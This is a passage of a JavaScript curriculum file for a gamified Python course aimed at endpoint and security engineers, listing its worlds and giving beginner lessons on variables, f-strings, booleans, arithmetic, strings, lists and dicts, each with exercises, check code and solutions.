/* ============================================================
   PYTHON QUEST: ENDPOINT EDITION — curriculum
   Full domain path for a security / endpoint / Intune engineer.
   Worlds 5-7 automate the live simulated environment (env.js):
   intune, graph, falcon — your code changes the portal in real time.
   ============================================================ */

/* tier: Foundation | Core | Advanced | Expert — drives the roadmap grouping & difficulty badge.
   prereq: human-readable "what you should finish first". outcome: what you can DO after this world. */
const WORLDS = [
  { id: "w1", name: "Foundations",        emoji: "🧱", tier: "Foundation", blurb: "Variables, text, numbers & logic — the atoms of Python.", prereq: "None — start here.", outcome: "Read and write basic Python: variables, strings, numbers, booleans." },
  { id: "w2", name: "Collections",        emoji: "🗂️", tier: "Foundation", blurb: "Lists, dicts & sets — your device inventory in code.", prereq: "World 1", outcome: "Model a device fleet with lists, dicts and sets." },
  { id: "w3", name: "Logic & Flow",       emoji: "🔁", tier: "Foundation", blurb: "Decisions, loops, comprehensions & error handling.", prereq: "Worlds 1–2", outcome: "Drive decisions and loop over data without crashing on bad input." },
  { id: "w4", name: "Functions & Time",   emoji: "🔧", tier: "Foundation", blurb: "Reusable tools, safe lookups & working with dates.", prereq: "Worlds 1–3", outcome: "Package logic into functions and do date math (e.g. stale devices)." },
  { id: "w25", name: "Classes & Objects",  emoji: "🏗️", tier: "Foundation", blurb: "Model state + behavior with classes: __init__, methods, properties, inheritance, and class vs dict vs dataclass.", prereq: "Worlds 1–4", outcome: "Write a class that holds state and behavior (like an API client), use properties and inheritance, and know when a class beats a dict." },
  { id: "w21", name: "Real-World Python",  emoji: "🧰", tier: "Core", blurb: "The real stdlib + requests: ipaddress, csv/json, hashlib, HTTP, debugging & a build-from-scratch capstone — the interview bridge.", prereq: "Classes & Objects (World 25)", outcome: "Parse real data, do IP/subnet math, hash & verify, call HTTP APIs with retries, debug, and build a tool from scratch." },
  { id: "w22", name: "Python at Work",     emoji: "🛠️", tier: "Core", blurb: "CLI tools (argparse), proper logging, itertools/functools, context managers, reading tracebacks & running Python locally.", prereq: "World 21", outcome: "Write real CLI tools with logging, wield stdlib idioms, read a traceback, and run Python in a real terminal." },
  { id: "w23", name: "Secure Python Coding", emoji: "🔒", tier: "Core", blurb: "Language-level secure coding: secrets, safe deserialization, literal_eval, SQL/command injection, path traversal.", prereq: "World 22", outcome: "Write Python that resists injection, unsafe deserialization, traversal and weak randomness — the security-architect lens." },
  { id: "w24", name: "Code Quality & Testing", emoji: "✅", tier: "Core", blurb: "Mocking, table-driven tests, type hints and TOML config — ship code others can trust and maintain.", prereq: "World 23", outcome: "Test code that calls external services, parametrize cases, add type hints, and read TOML config." },
  { id: "w5", name: "Intune Simulator",   emoji: "🖥️", tier: "Core", blurb: "Automate a live mock Intune — watch tags apply in real time.", prereq: "World 24", outcome: "Automate endpoint management: tag, categorise, remediate, report." },
  { id: "w6", name: "Graph API",          emoji: "🌐", tier: "Core", blurb: "Auth, GET/PATCH, pagination & 429 retry — real API skills.", prereq: "Worlds 1–5", outcome: "Call a real-style REST API: auth, paging, updates, rate-limit retries." },
  { id: "w7", name: "Security Boss",      emoji: "🛡️", tier: "Core", blurb: "CrowdStrike triage, IOC hashing & auto-remediation.", prereq: "Worlds 1–6", outcome: "Triage EDR detections, hash IOCs and build an auto-remediation flow." },
  { id: "w8", name: "Advanced Python",    emoji: "🧠", tier: "Core", blurb: "Generators, decorators, dataclasses, regex & exceptions.", prereq: "Worlds 1–4", outcome: "Use generators, decorators, dataclasses and regex like a pro." },
  { id: "w9", name: "API Security",       emoji: "🔑", tier: "Advanced", blurb: "JWTs, OAuth, scopes & input validation in Python.", prereq: "Worlds 6 & 8", outcome: "Verify JWTs, enforce scopes and validate untrusted input." },
  { id: "w10", name: "CI/CD & Automation", emoji: "⚙️", tier: "Advanced", blurb: "Tests, retries, secret scanning & dependency checks.", prereq: "Worlds 4 & 8", outcome: "Write tests, scan for secrets and gate a pipeline in code." },
  { id: "w11", name: "Log Analytics",     emoji: "📊", tier: "Advanced", blurb: "Counter, parsing & detecting attacks in log data.", prereq: "Worlds 2–4 & 8", outcome: "Parse logs and detect brute-force / top-talker patterns." },
  { id: "w12", name: "Cloud Security",    emoji: "☁️", tier: "Advanced", blurb: "boto3-style automation: public buckets, encryption & IAM.", prereq: "Worlds 5–6", outcome: "Audit cloud posture: public buckets, encryption, over-broad IAM." },
  { id: "w13", name: "Container & K8s",   emoji: "🐳", tier: "Advanced", blurb: "Audit pods: privileged, root, :latest & env secrets.", prereq: "Worlds 2–4", outcome: "Audit Kubernetes workloads for unsafe settings." },
  { id: "w14", name: "Detection Eng",     emoji: "🚨", tier: "Advanced", blurb: "Write SIEM rules: thresholds, correlation & alerts.", prereq: "Worlds 11 & 7", outcome: "Write detection rules with thresholds and correlation." },
  { id: "w15", name: "Secrets Mgmt",      emoji: "🔑", tier: "Advanced", blurb: "Vault automation: find stale, rotate & revoke leaked.", prereq: "Worlds 4 & 10", outcome: "Automate secret hygiene: find stale, rotate, revoke leaked." },
  { id: "w16", name: "Incident Response", emoji: "🧭", tier: "Expert", blurb: "Timeline, IOCs, scoping & a full incident report.", prereq: "Worlds 7, 11 & 14", outcome: "Build an incident timeline, scope blast radius and report." },
  { id: "w17", name: "IAM & KMS",         emoji: "🔐", tier: "Expert", blurb: "Key rotation, over-shared keys & admins without MFA.", prereq: "Worlds 9 & 12", outcome: "Audit identities and keys: rotation, over-share, missing MFA." },
  { id: "w18", name: "Threat Modeling",   emoji: "🧩", tier: "Expert", blurb: "STRIDE: map spoofing/tampering/injection & score risk.", prereq: "Worlds 9 & 16", outcome: "Run a STRIDE threat model and score risk in code." },
  { id: "w19", name: "Web Exploitation",  emoji: "🕷️", tier: "Expert", blurb: "Catch IDOR, SSRF, open-redirect & CSRF in code.", prereq: "Worlds 9 & 18", outcome: "Spot and fix IDOR, SSRF, open-redirect and CSRF." },
  { id: "w20", name: "Compliance",        emoji: "📋", tier: "Expert", blurb: "PII, retention, access review & a compliance report.", prereq: "Worlds 16–18", outcome: "Detect PII, enforce retention and produce a compliance report." },
];
const TIERS = ["Foundation", "Core", "Advanced", "Expert"];
const TIER_INFO = {
  Foundation: { emoji: "🟢", desc: "Core Python you'll use in every script." },
  Core:       { emoji: "🔵", desc: "Your day-job automation: Intune, Graph, EDR." },
  Advanced:   { emoji: "🟠", desc: "Security engineering: APIs, cloud, detections." },
  Expert:     { emoji: "🔴", desc: "Architect-level: IR, IAM, threat modeling, compliance." },
};

const LESSONS = [
  /* ================= WORLD 1: FOUNDATIONS ================= */
  {
    id: "l1", world: "w1", title: "First Contact", xp: 40,
    story: `Welcome, architect. 👋 A <b>variable</b> is a labelled box that holds a value. Let's store a device name.`,
    deepDive: `In Python a variable is a <b>name bound to an object</b>. You don't declare a type — Python is <i>dynamically typed</i>, so the same name can later point at a different kind of value. Assignment (<code>=</code>) means "make this name refer to that object".
<pre>device_name = "LAPTOP-01"   # name -> a string object
count = 42                  # name -> an int object
count = "now a string"      # totally legal: rebinding</pre>
<p>Convention: variable names use <code>snake_case</code>, start with a letter/underscore, and should be descriptive (<code>device_name</code>, not <code>d</code>). Everything in Python — strings, numbers, lists, even functions — is an object.</p>`,
    examples: [
      `<b>Inspect a value's type:</b> <code>type("LAPTOP-01")</code> → <code>&lt;class 'str'&gt;</code>; <code>type(42)</code> → <code>&lt;class 'int'&gt;</code>.`,
      `<b>Rebinding:</b> <code>status = "online"</code> then <code>status = "offline"</code> — the name now points at the second string; the first is discarded.`,
    ],
    pitfalls: [
      `Quotes matter: <code>device_name = LAPTOP-01</code> (no quotes) is a NameError — Python thinks LAPTOP-01 is another variable.`,
      `<code>=</code> assigns, <code>==</code> compares. Mixing them up is the #1 beginner bug.`,
      `Names are case-sensitive: <code>Device</code> and <code>device</code> are different variables.`,
    ],
    why: `Everything else builds on this. Interviewers sometimes probe "is Python statically or dynamically typed?" — the answer (dynamic, names bind to objects) signals you understand the language model, not just syntax.`,
    keyPoints: [
      "A variable is a name bound to an object; no type declaration needed.",
      "Use = to assign, snake_case for names, quotes for text values.",
      "Everything in Python is an object.",
    ],
    references: [
      { title: "Python Tutorial — An informal introduction", url: "https://docs.python.org/3/tutorial/introduction.html" },
      { title: "PEP 8 — Naming conventions", url: "https://peps.python.org/pep-0008/#naming-conventions" },
      { title: "Python docs — tutorial", url: "https://docs.python.org/3/tutorial/" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `Create a variable with <code>=</code> (means "put right side into left side"). Show it with <code>print()</code>. Text in quotes is a <b>string</b>.
<pre>hostname = "SERVER-01"
print(hostname)</pre>`,
    task: `Create <code>device_name</code> set to exactly <code>"LAPTOP-01"</code> and print it.`,
    starter: `# Create your variable below\n`,
    check: `
if 'device_name' not in globals():
    _feedback = "I can't find a variable named device_name yet."
elif device_name == "LAPTOP-01":
    _passed = True; _feedback = "Nailed it — your first variable. 🎉"
else:
    _feedback = f"device_name is '{device_name}', but it must be exactly 'LAPTOP-01'."
`,
    hints: ['Use =', 'Text needs quotes: "LAPTOP-01"', 'device_name = "LAPTOP-01"'],
    solution: `device_name = "LAPTOP-01"\nprint(device_name)`,
  },
  {
    id: "l2", world: "w1", title: "Building a Tag", xp: 40,
    story: `Tagging systems join small facts into one label. Build <code>Windows-11</code> from two facts.`,
    deepDive: `An <b>f-string</b> (formatted string literal, Python 3.6+) lets you embed expressions directly inside a string by prefixing it with <code>f</code> and wrapping code in <code>{ }</code>:
<pre>os_name = "Windows"; ver = "11"
tag = f"{os_name}-{ver}"        # "Windows-11"
score = 0.8732
f"{score:.1%}"                  # "87.3%"  (format spec after :)
f"{os_name.upper()}"           # expressions work too -> "WINDOWS"</pre>
<p>f-strings are faster and far more readable than old <code>%</code> or <code>.format()</code> styles, which is why they're the modern default.</p>`,
    examples: [
      `<b>Format specs:</b> <code>f"{42:04d}"</code> → <code>"0042"</code> (zero-pad); <code>f"{3.14159:.2f}"</code> → <code>"3.14"</code> (2 decimals).`,
      `<b>Building a log line:</b> <code>f"[{level}] device {name} is {state}"</code> → <code>"[WARN] device PC-1 is offline"</code>.`,
    ],
    pitfalls: [
      `Forgetting the <code>f</code> prefix: <code>"{os_name}"</code> prints the literal braces, not the value.`,
      `Quote clashes: inside an <code>f"..."</code> use single quotes for dict keys — <code>f"{d['os']}"</code>.`,
      `<b>Security:</b> never build SQL/shell/HTML by f-string interpolation of untrusted input — that's injection. Use parameterized queries / proper escaping instead.`,
    ],
    why: `You'll use f-strings constantly — tags, log messages, report rows, API URLs. The security-relevant nuance (don't f-string untrusted data into SQL) is a great thing to mention in an interview.`,
    keyPoints: [
      "Prefix with f, embed expressions in { }.",
      "Format specs go after a colon: {value:.2f}, {n:04d}, {x:.1%}.",
      "Great for display; NOT for building SQL/shell from untrusted input.",
    ],
    references: [
      { title: "Python docs — Formatted string literals", url: "https://docs.python.org/3/reference/lexical_analysis.html#f-strings" },
      { title: "Format Specification Mini-Language", url: "https://docs.python.org/3/library/string.html#format-specification-mini-language" },
      { title: "Python docs — tutorial", url: "https://docs.python.org/3/tutorial/" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `An <b>f-string</b> drops variables into text — put <code>f</code> before the quote and wrap variables in <code>{ }</code>:
<pre>os_name = "Windows"
ver = "11"
tag = f"{os_name}-{ver}"   # "Windows-11"</pre>`,
    task: `Using the given variables, make <code>tag</code> equal <code>"Windows-11"</code> with an f-string.`,
    starter: `os_name = "Windows"\nos_version = "11"\n\n# Build the tag\n`,
    check: `
if 'tag' not in globals():
    _feedback = "Create a variable named tag."
elif tag == "Windows-11":
    _passed = True; _feedback = "Perfect tag! f-strings will be everywhere from here. ✨"
else:
    _feedback = f"Your tag is '{tag}', we want 'Windows-11'."
`,
    hints: ['f"..."', 'f"{os_name}-{os_version}"', 'tag = f"{os_name}-{os_version}"'],
    solution: `os_name = "Windows"\nos_version = "11"\n\ntag = f"{os_name}-{os_version}"\nprint(tag)`,
  },
  {
    id: "l3", world: "w1", title: "Compliant or Not?", xp: 50,
    story: `Compliance is yes/no. In Python that's a <b>boolean</b>: <code>True</code> / <code>False</code>. 80+ passes.`,
    deepDive: `<code>bool</code> has two values: <code>True</code> and <code>False</code>. Comparison operators produce booleans, and you combine them with <code>and</code> / <code>or</code> / <code>not</code>:
<pre>score >= 80            # True or False
a == b                 # equal?
a != b                 # not equal
x > 0 and x < 100      # both must hold
not compliant          # flips it</pre>
<p><b>Truthiness:</b> Python treats many values as "falsy" in a condition — <code>0</code>, <code>""</code>, <code>[]</code>, <code>{}</code>, <code>None</code> are all False-like; almost everything else is "truthy". So <code>if devices:</code> means "if the list is non-empty".</p>`,
    examples: [
      `<b>Comparisons:</b> <code>10 == 10</code> → True · <code>7 >= 80</code> → False · <code>"a" != "b"</code> → True.`,
      `<b>Truthiness:</b> <code>if not results:</code> runs when <code>results</code> is empty — cleaner than <code>if len(results) == 0</code>.`,
    ],
    pitfalls: [
      `<code>=</code> (assign) vs <code>==</code> (compare) — a classic bug inside <code>if</code>.`,
      `<code>==</code> compares values; <code>is</code> compares identity. Use <code>== </code> for values, <code>is None</code> only for None.`,
      `<code>True</code>/<code>False</code> are capitalized in Python (not <code>true</code>/<code>false</code>).`,
    ],
    why: `Every rule, filter, and guard clause returns a boolean. Knowing truthiness lets you write idiomatic checks (<code>if not token:</code>) that interviewers recognize as "Pythonic".`,
    keyPoints: [
      "Comparisons (==, !=, <, >=) yield booleans; combine with and/or/not.",
      "Falsy: 0, '', [], {}, None. Truthy: basically everything else.",
      "Use == for values, is only for None.",
    ],
    references: [
      { title: "Python docs — Truth value testing", url: "https://docs.python.org/3/library/stdtypes.html#truth-value-testing" },
      { title: "Python docs — Boolean operations", url: "https://docs.python.org/3/library/stdtypes.html#boolean-operations-and-or-not" },
      { title: "Python docs — tutorial", url: "https://docs.python.org/3/tutorial/" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `Comparisons produce booleans. <code>=</code> assigns, <code>==</code> compares:
<pre>10 == 10   # True
7 >= 80    # False</pre>`,
    task: `A device counts as compliant only if its <code>score</code> is 80 or higher <b>and</b> it is <code>managed</code>. Given <code>score = 85</code> and <code>managed = False</code>, set <code>is_compliant</code> accordingly.`,
    starter: `score = 85\nmanaged = False\n\n# Compliant only if score >= 80 AND the device is managed\n`,
    check: `
if 'is_compliant' not in globals():
    _feedback = "Create is_compliant."
elif is_compliant is False:
    _passed = True; _feedback = "Right — the score passes (85 >= 80) but the device isn't managed, so overall it's non-compliant. 🎯"
elif is_compliant is True:
    _feedback = "The score passes, but managed is False — BOTH conditions must hold. How do you require two things at once?"
else:
    _feedback = "is_compliant should be a boolean (True/False)."
`,
    hints: ['You need BOTH conditions true at once — which keyword combines them?', 'score >= 80 gives one boolean; combine it with the managed flag.'],
    solution: `score = 85\nmanaged = False\n\nis_compliant = score >= 80 and managed\nprint(is_compliant)`,
  },
  {
    id: "l4", world: "w1", title: "Compliance Math", xp: 50,
    story: `Reports need numbers. Compute a compliance percentage from counts.`,
    deepDive: `Python has two main number types: <code>int</code> (whole numbers, unlimited size) and <code>float</code> (decimals). The arithmetic operators:
<pre>+  -  *            add, subtract, multiply
/                  true division  -> always a float (4/2 == 2.0)
//                 floor division -> drops the remainder (7//2 == 3)
%                  modulo         -> the remainder (7%2 == 1)
**                 power          (2**10 == 1024)
round(x, n)        round to n decimals</pre>
<p>Operator precedence follows math (<code>*</code>/<code>/</code> before <code>+</code>/<code>-</code>); use parentheses to be explicit.</p>`,
    examples: [
      `<b>Percentage:</b> <code>round(4 / 6 * 100)</code> → <code>67</code>. The <code>/</code> gives 0.666…, ×100, then round to a whole number.`,
      `<b>Floor vs true division:</b> <code>7 / 2</code> → <code>3.5</code>; <code>7 // 2</code> → <code>3</code>; <code>7 % 2</code> → <code>1</code>.`,
    ],
    pitfalls: [
      `<code>/</code> always returns a float in Python 3 (<code>4/2</code> is <code>2.0</code>, not <code>2</code>) — use <code>//</code> if you want an integer.`,
      `Floating-point isn't exact: <code>0.1 + 0.2</code> → <code>0.30000000000000004</code>. Round for display; use <code>decimal</code>/<code>int cents</code> for money.`,
      `Precedence surprises: <code>compliant / total * 100</code> is fine, but add parentheses when unsure.`,
    ],
    why: `Security reporting is full of rates and thresholds — compliance %, coverage %, risk scores. Clean numeric handling (and knowing float quirks) keeps dashboards correct.`,
    keyPoints: [
      "int vs float; / is float division, // is floor division, % is remainder.",
      "round(x, n) for display; floats are approximate.",
      "Use parentheses to make precedence explicit.",
    ],
    references: [
      { title: "Python Tutorial — Numbers", url: "https://docs.python.org/3/tutorial/introduction.html#numbers" },
      { title: "Floating-Point Arithmetic: Issues and Limitations", url: "https://docs.python.org/3/tutorial/floatingpoint.html" },
      { title: "Python docs — tutorial", url: "https://docs.python.org/3/tutorial/" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `Python does math with <code>+ - * /</code>. <code>round()</code> rounds:
<pre>rate = 4 / 6        # 0.666...
pct = round(rate * 100)   # 67</pre>`,
    task: `Your fleet has <code>13</code> compliant devices out of <code>17</code> total. Compute <code>percent</code> as a rounded whole-number percentage for the dashboard.`,
    starter: `compliant = 13\ntotal = 17\n\n# percent = ?\n`,
    check: `
if 'percent' not in globals():
    _feedback = "Create percent."
elif percent == 76:
    _passed = True; _feedback = "76% — 13/17 is 76.47%, rounded to a whole number. You just built a KPI. 📊"
elif percent == 76.47058823529412:
    _feedback = "Close — that's the raw ratio. Round it to a whole number for the dashboard."
else:
    _feedback = f"Expected 76, got {percent}. Divide compliant by total, scale to 100, then round."
`,
    hints: ['Divide compliant by total, then scale the ratio up to 100.', 'Wrap the whole expression in round() to get a clean whole number.'],
    solution: `compliant = 13\ntotal = 17\n\npercent = round(compliant / total * 100)\nprint(percent)`,
  },
  {
    id: "l5", world: "w1", title: "Clean the Hostname", xp: 50,
    story: `Real data is messy — extra spaces, wrong case. String methods clean it up.`,
    deepDive: `Strings are <b>immutable</b> — methods never change the original; they return a <i>new</i> string. The essentials:
<pre>s.strip()          trim leading/trailing whitespace
s.lower() / upper()change case
s.replace(a, b)    swap substrings
s.split(",")       -> list of parts
",".join(parts)    list -> one string
s.startswith(x) / endswith(x)
s[0]  s[-1]  s[1:4]  slicing</pre>
<p>Because they return new strings, you can <b>chain</b> them: <code>raw.strip().upper()</code>.</p>`,
    examples: [
      `<b>Normalize a hostname:</b> <code>"  Laptop-01 ".strip().upper()</code> → <code>"LAPTOP-01"</code>.`,
      `<b>Parse a CSV line:</b> <code>"PC-1,Windows,true".split(",")</code> → <code>["PC-1", "Windows", "true"]</code>.`,
      `<b>Build a path/CSV row:</b> <code>"-".join(["win", "11", "corp"])</code> → <code>"win-11-corp"</code>.`,
    ],
    pitfalls: [
      `Strings are immutable: <code>s.upper()</code> alone does nothing unless you assign it (<code>s = s.upper()</code>).`,
      `Comparisons are case-sensitive: <code>"Windows" == "windows"</code> is False — normalize first.`,
      `<code>split()</code> with no argument splits on any whitespace; <code>split(",")</code> splits only on commas.`,
    ],
    why: `Log parsing, hostname/identity normalization, and cleaning API fields are daily security tasks. Chaining string methods is the fast, readable way interviewers expect.`,
    keyPoints: [
      "Strings are immutable — methods return new strings (assign the result).",
      "strip/lower/upper/replace/split/join cover most data cleaning.",
      "Chain methods: raw.strip().lower().",
    ],
    references: [
      { title: "Python docs — String methods", url: "https://docs.python.org/3/library/stdtypes.html#string-methods" },
      { title: "Python docs — Text sequence type str", url: "https://docs.python.org/3/library/stdtypes.html#text-sequence-type-str" },
      { title: "Python docs — tutorial", url: "https://docs.python.org/3/tutorial/" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `Strings have built-in tools:
<pre>s = "  pc-1 "
s.strip()    # "pc-1"  (trim spaces)
s.upper()    # "  PC-1 "
"a,b".split(",")  # ["a","b"]</pre>
You can chain them: <code>s.strip().upper()</code>.`,
    task: `<code>raw</code> holds a messy fully-qualified name: <code>"  Laptop-01.contoso.com  "</code>. Extract just the <b>short hostname</b>, trimmed and UPPERCASE (result: <code>"LAPTOP-01"</code>).`,
    starter: `raw = "  Laptop-01.contoso.com  "\n\n# hostname = just the short name, UPPERCASE\n`,
    check: `
if 'hostname' not in globals():
    _feedback = "Create hostname."
elif hostname == "LAPTOP-01":
    _passed = True; _feedback = "Spotless — trimmed, split off the domain, and upper-cased. Chaining is a daily move. 🧼"
elif hostname == "LAPTOP-01.CONTOSO.COM":
    _feedback = "Almost — you still have the domain attached. Take only the part before the first dot."
else:
    _feedback = f"Expected 'LAPTOP-01', got '{hostname}'. Trim it, take the piece before the first '.', then upper-case."
`,
    hints: ['Three steps: trim the spaces, take the part before the first dot, then upper-case.', 'Chain them: .strip(), then .split(".") and index [0], then .upper().'],
    solution: `raw = "  Laptop-01.contoso.com  "\n\nhostname = raw.strip().split(".")[0].upper()\nprint(hostname)`,
  },

  {
    id: "c1", world: "w1", title: "Capstone: Device Label Builder", xp: 150,
    story: `No hints. Turn three facts into one normalized device label and a status line — the string work every tagging system does.`,
    deepDive: `Compose small pieces into one clean output: build the tag, decide the status, format the summary. Keep each step obvious.`,
    why: `A tiny end-to-end build proves you can chain variables, conditionals and f-strings into a correct result without scaffolding.`,
    keyPoints: ["Lowercase and join to normalize a label.", "Use a conditional expression for status.", "Assemble the final string with an f-string."],
    references: [
      { title: "Python docs — f-strings", url: "https://docs.python.org/3/reference/lexical_analysis.html#f-strings" },
      { title: "Python docs — tutorial", url: "https://docs.python.org/3/tutorial/" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `From <code>os_name</code>, <code>version</code>, <code>compliant</code>, build a lowercase tag, an ok/review status, and a summary line.`,
    task: `Build <code>tag</code> = <code>f"{os_name}-{version}"</code> lowercased, <code>status</code> = <code>"ok"</code> if <code>compliant</code> else <code>"review"</code>, and <code>summary</code> = <code>f"{name}: {tag} [{status}]"</code>.`,
    starter: `name = "LAPTOP-01"\nos_name = "Windows"\nversion = "11"\ncompliant = False\n\n# tag, status, summary = ?\n`,
    check: `
if 'summary' not in globals():
    _feedback = "Create summary (and tag, status)."
elif summary == "LAPTOP-01: windows-11 [review]":
    _passed = True; _feedback = "🏆 Clean end-to-end: normalized tag, status, formatted summary."
else:
    _feedback = f"Expected 'LAPTOP-01: windows-11 [review]', got {globals().get('summary')!r}."
`,
    hints: [],
    solution: `name = "LAPTOP-01"\nos_name = "Windows"\nversion = "11"\ncompliant = False\n\ntag = f"{os_name}-{version}".lower()\nstatus = "ok" if compliant else "review"\nsummary = f"{name}: {tag} [{status}]"\nprint(summary)`,
  },

  /* ================= WORLD 2: COLLECTIONS ================= */
  {
    id: "l6", world: "w2", title: "The Inventory List", xp: 50,
    story: `Fleets have thousands of devices. A <b>list</b> holds many values in order.`,
    deepDive: `A <b>list</b> is an ordered, <i>mutable</i> sequence. Indexing starts at <b>0</b>; negative indexes count from the end. Core operations:
<pre>devices = ["PC-1", "PC-2"]
devices.append("PC-3")     # add one to the end
devices.extend(["PC-4"])   # add many
devices.insert(0, "PC-0")  # insert at index
devices.pop()              # remove & return last
devices.remove("PC-2")     # remove by value
len(devices)               # how many
devices[0]  devices[-1]    # first / last
devices[1:3]               # slice (items 1,2)</pre>`,
    examples: [
      `<b>Slicing:</b> <code>["a","b","c","d"][1:3]</code> → <code>["b","c"]</code> (start inclusive, end exclusive).`,
      `<b>Grow an inventory:</b> start <code>[]</code>, loop results, <code>append</code> each — the standard "collect as you go" pattern.`,
    ],
    pitfalls: [
      `Off-by-one: index <code>len(lst)</code> is out of range (valid indexes are 0 … len−1).`,
      `<code>append(x)</code> adds one item; <code>extend(xs)</code> adds each item of xs. <code>append([1,2])</code> nests a list inside.`,
      `Don't modify a list while iterating over it — iterate a copy or build a new list.`,
    ],
    why: `Device inventories, scan results, log lines — all lists. Fluent list ops (append, slice, len) are assumed knowledge and the base for loops and comprehensions later.`,
    keyPoints: [
      "Lists are ordered and mutable; indexing is 0-based, -1 is last.",
      "append (one), extend (many), pop/remove, len, slicing [a:b].",
      "Never mutate a list while looping over it.",
    ],
    references: [
      { title: "Python Tutorial — Data structures (lists)", url: "https://docs.python.org/3/tutorial/datastructures.html" },
      { title: "Python docs — Sequence types", url: "https://docs.python.org/3/library/stdtypes.html#sequence-types-list-tuple-range" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `<pre>devices = ["PC-1", "PC-2"]
devices.append("PC-3")  # add
len(devices)            # 3
devices[0]              # "PC-1" (starts at 0)
devices[-1]             # last</pre>`,
    task: `Append every name in <code>new_devices</code> to <code>inventory</code>, then set <code>total</code> to the new device count and <code>last_three</code> to the last three device names (use a slice).`,
    starter: `inventory = ["LAPTOP-01", "LAPTOP-02", "PHONE-07"]\nnew_devices = ["TABLET-03", "KIOSK-04", "VM-05"]\n\n# onboard each new device, then report total and the last three names\n`,
    check: `
_exp_last = ["TABLET-03", "KIOSK-04", "VM-05"]
if 'total' not in globals() or 'last_three' not in globals():
    _feedback = "Set both total and last_three."
elif total == 6 and inventory[:3] == ["LAPTOP-01", "LAPTOP-02", "PHONE-07"] and last_three == _exp_last:
    _passed = True; _feedback = "Six devices onboarded; a tail slice grabbed the newest three. 📝"
else:
    _feedback = f"Expected total=6 and last_three={_exp_last}. Got total={globals().get('total')}, last_three={globals().get('last_three')}."
`,
    hints: ['Loop new_devices and append each name onto inventory.', 'len() gives the count; a negative slice like names[-3:] grabs the tail.', 'Build both results — the count comes from len, and the newest names from a tail slice of the grown list.'],
    solution: `inventory = ["LAPTOP-01", "LAPTOP-02", "PHONE-07"]\nnew_devices = ["TABLET-03", "KIOSK-04", "VM-05"]\n\nfor name in new_devices:\n    inventory.append(name)\ntotal = len(inventory)\nlast_three = inventory[-3:]\nprint(inventory, total, last_three)`,
  },
  {
    id: "l7", world: "w2", title: "A Device Has Properties", xp: 60,
    story: `A real device has an OS, compliance, an owner. A <b>dictionary</b> stores labelled properties — exactly how Graph hands you a device.`,
    deepDive: `A <b>dict</b> maps <b>keys</b> to <b>values</b>. Keys are unique and must be hashable (strings, numbers, tuples). Lookups are fast (O(1) average).
<pre>device = {"name": "PC-1", "os": "Windows", "compliant": True}
device["os"]              # "Windows"  (KeyError if missing!)
device.get("owner")       # None if missing (safe)
device.get("owner", "-")  # default if missing
device["owner"] = "alice" # add or update a key
device.keys() / .values() / .items()  # iterate</pre>
<p>JSON objects from APIs (Graph, Intune, Falcon) decode straight into Python dicts — so mastering dicts is mastering API data.</p>`,
    examples: [
      `<b>Iterate:</b> <code>for k, v in device.items(): print(k, v)</code> walks every key/value pair.`,
      `<b>Nested access:</b> for <code>{"user": {"email": "a@b.com"}}</code>, read <code>data["user"]["email"]</code>.`,
    ],
    pitfalls: [
      `<code>device["owner"]</code> raises <b>KeyError</b> if the key is missing — use <code>.get("owner", default)</code> for untrusted data.`,
      `Keys are case- and type-sensitive: <code>"OS"</code> ≠ <code>"os"</code>, <code>1</code> ≠ <code>"1"</code>.`,
      `Dict values can be any type (lists, other dicts) — but keys must be hashable (no lists as keys).`,
    ],
    why: `Almost every API response is JSON → dict. "How do you safely read a possibly-missing field?" (answer: <code>.get()</code>) is a very common practical question.`,
    keyPoints: [
      "Dicts map unique hashable keys to values; lookups are fast.",
      "[] raises KeyError on miss; .get(key, default) is safe.",
      "API/JSON data is dicts (and lists of dicts).",
    ],
    references: [
      { title: "Python Tutorial — Dictionaries", url: "https://docs.python.org/3/tutorial/datastructures.html#dictionaries" },
      { title: "Python docs — Mapping type dict", url: "https://docs.python.org/3/library/stdtypes.html#mapping-types-dict" },
      { title: "Python docs — data structures", url: "https://docs.python.org/3/tutorial/datastructures.html" },
      { title: "📺 Corey Schafer — Python tutorials (video)", url: "https://www.youtube.com/@coreyms" },
    ],
    concept: `<pre>device = {"name": "PC-1", "os": "Windows", "compliant": True}
device["os"]            # "Windows"
device["os"] = "Win11"  # change</pre>`,
    task: `Build <code>device</code> with <code>name</code>="LAPTOP-01", <code>os</code>="Windows", <code>compliant</code>=False and <code>risk_score</code>=85. Read its OS into <code>device_os</code>, then set <code>needs_review</code> to True when the device is non-compliant OR its risk_score is at least 70.`,
    starter: `# Build the device dict, then derive device_os and needs_review\n`,
    check: `
if 'device' not in globals() or not isinstance(device, dict):
    _feedback = "Create a dict named device."
elif (device.get("name")=="LAPTOP-01" and device.get("os")=="Windows"
      and device.get("compliant") is False and device.get("risk_score")==85
      and globals().get("device_os")=="Windows" and globals().get("needs_review") is True):
    _passed = True; _feedback = "Built the record and derived a decision straight from its fields. 🗂️"
else:
    _feedback = "Build the full device dict, set device_os from its os, and needs_review from the compliant/risk_score fields."
`,
    hints: ['Keys and string values need quotes; True/False and numbers do not.', 'Read a field with device["os"]; combine two conditions with or.', 'needs_review should be True when the device is non-compliant or its score crosses the threshold — build it from both fields.'],
    solution: `device = {"name": "LAPTOP-01", "os": "Windows", "compliant": False, "risk_score": 85}\ndevice_os = device["os"]\nneeds_review = (not device["compliant"]) or device["risk_score"] >= 70\nprint(device_os, needs_review)`,
  },
  {
    id: "l8", world: "w2", title: "The Tag Map", xp: 60,
    story: `Core shape of a tagging system: a dict mapping each device to a <b>list</b> of tags.`,
    deepDive: `Real data is <b>nested</b> — dicts holding lists, lists holding dicts. A tag map is a dict whose values are lists:
<pre>device_tags = {
    "PC-1": ["windows", "corporate"],
    "PC-2": ["macos"],
}
device_tags["PC-1"].append("compliant")   # mutate the inner list
device_tags["PC-3"] = []                   # add a new device
"PC-1" in device_tags                      # membership check</pre>
